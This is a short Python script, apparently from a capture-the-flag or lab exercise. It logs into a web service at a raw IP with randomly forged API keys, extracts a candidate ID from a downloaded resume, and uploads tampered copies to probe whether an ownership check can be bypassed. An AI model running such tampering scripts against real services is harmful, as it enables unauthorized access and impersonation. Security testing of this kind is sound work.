import requests, random, string, io, zipfile, re, time
B="http://110.42.47.164:32005"
def newsess():
    for _ in range(6):
        s=requests.Session(); s.headers["User-Agent"]="Mozilla/5.0"
        try:
            s.get(B+"/login",timeout=15)
            r=s.post(B+"/login",data={"api_key":"sk-"+"".join(random.choices(string.ascii_lowercase+string.digits,k=16))},timeout=15,allow_redirects=False)
            if r.status_code==302: return s
        except Exception: pass
        time.sleep(2)
    raise RuntimeError("login")

s=newsess()
d=s.get(B+"/profile/resume.docx",timeout=25).content
cid=re.search(rb'XLS-2026-[0-9A-F]{8}',d).group(0).decode()
print("我的编号:",cid)
# 把编号替换成假的
bad=d.replace(cid.encode(), b"XLS-2026-DEADBEEF")
r=s.post(B+"/apply/llm-red-team",files={"resume":("resume.docx",bad,"application/vnd.openxmlformats-officedocument.wordprocessingml.document")},timeout=90,allow_redirects=False)
print("改成假编号投递:",r.status_code, r.headers.get("Location"))
if r.status_code==302:
    t=s.get(B+r.headers["Location"],timeout=20).text
    txt=re.sub(r'<[^>]+>',' ',t)
    print("  页面提示:", "不是本人" in txt, [x for x in re.findall(r'<span>([^<]{4,40})</span>',t)][:6])
# 完全删掉编号
noid=d.replace(cid.encode(), b"NOIDHERE00")
r2=s.post(B+"/apply/llm-red-team",files={"resume":("resume.docx",noid,"application/vnd.openxmlformats-officedocument.wordprocessingml.document")},timeout=90,allow_redirects=False)
print("删掉编号投递:",r2.status_code, r2.headers.get("Location"))
